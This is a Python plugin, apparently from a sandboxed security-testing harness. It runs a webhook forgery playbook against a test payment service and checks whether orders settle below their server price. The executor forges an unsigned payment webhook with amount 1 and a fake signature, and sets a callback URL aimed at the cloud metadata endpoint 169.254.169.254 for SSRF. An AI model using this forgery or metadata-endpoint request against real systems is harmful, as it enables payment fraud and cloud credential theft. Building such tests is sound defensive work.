"""P5 — webhook forgery / SSRF playbook (executor + its oracle check).

Self-contained plugin: the executor and the invariant check it proves live
together and self-register. Imports contracts/proxy only — never oracle.

Its check co-registers on INV-AMOUNT-SERVERSIDE (CHECKS is a list per invariant,
so it sits alongside P6's without overwriting it) and reads ONLY STATE["webhook"].
"""
from __future__ import annotations

from ..contracts import AttackPath, PolicyVerdict, ImpactItem, ImpactKind
from ..proxy import SafetyProxy
from ._registry import register_attack, register_check, register_impact


@register_attack("P5")
async def run_webhook_forgery(proxy: SafetyProxy) -> tuple[AttackPath, dict, dict]:
    """P5 — a forged, unsigned payment webhook settles an order below its price."""
    await proxy.post("/admin/reset", json={}, action="reset sandbox")
    r = await proxy.post(
        "/pay/order",
        json={"user": "attacker", "product": "prime"},
        action="create order (server_price=500000)",
    )
    oid = r.json()["order_id"]

    before = (await proxy.get("/state", action="observe state (before forgery)")).json()
    await proxy.post(
        "/webhook/payment",
        json={
            "order_id": oid,
            "amount": 1,                      # attacker-chosen, != server_price
            "signature": "forged",            # unverified — no HMAC / source allowlist
            "callback_url": "http://169.254.169.254/latest/meta-data/",  # SSRF-flavored
        },
        action="forge unsigned settlement webhook (amount=1)",
    )
    after = (await proxy.get("/state", action="observe state (after forgery)")).json()

    path = AttackPath(
        id=f"webhook-{oid}",
        hops=list(proxy.steps),
        boundaries_crossed=["payment gateway webhook <-> settlement"],
    )
    return path, before, after


@register_check("INV-AMOUNT-SERVERSIDE")
def _check_amount_webhook(inv_id: str, before: dict, after: dict) -> PolicyVerdict:
    # DEFENSIVE: reads ONLY the webhook namespace; returns violated=False when it
    # is absent (other playbooks' campaigns import this check too).
    bad = {
        oid: o
        for oid, o in after.get("webhook", {}).get("orders", {}).items()
        if o.get("settled_amount") is not None
        and o.get("settled_amount") != o.get("server_price")
    }
    return PolicyVerdict(
        invariant_id=inv_id,
        violated=bool(bad),
        evidence={"mispriced_settlements": bad},
    )


@register_impact("INV-AMOUNT-SERVERSIDE")
def _impact_webhook_underpaid(inv_id: str, state: dict) -> list[ImpactItem]:
    # Order settled below its server price: the difference is revenue lost.
    out = []
    for oid, o in (state.get("webhook") or {}).get("orders", {}).items():
        settled = o.get("settled_amount")
        if settled is not None and settled < o.get("server_price", 0):
            out.append(ImpactItem(
                kind=ImpactKind.FINANCIAL_LOSS, amount_vnd=o["server_price"] - settled,
                asset_key=f"webhook_order:{oid}", invariant_id=inv_id,
                entities={"users": [o.get("user", "unknown")], "orders": [oid]},
                detail="settled below server price via forged webhook",
            ))
    return out
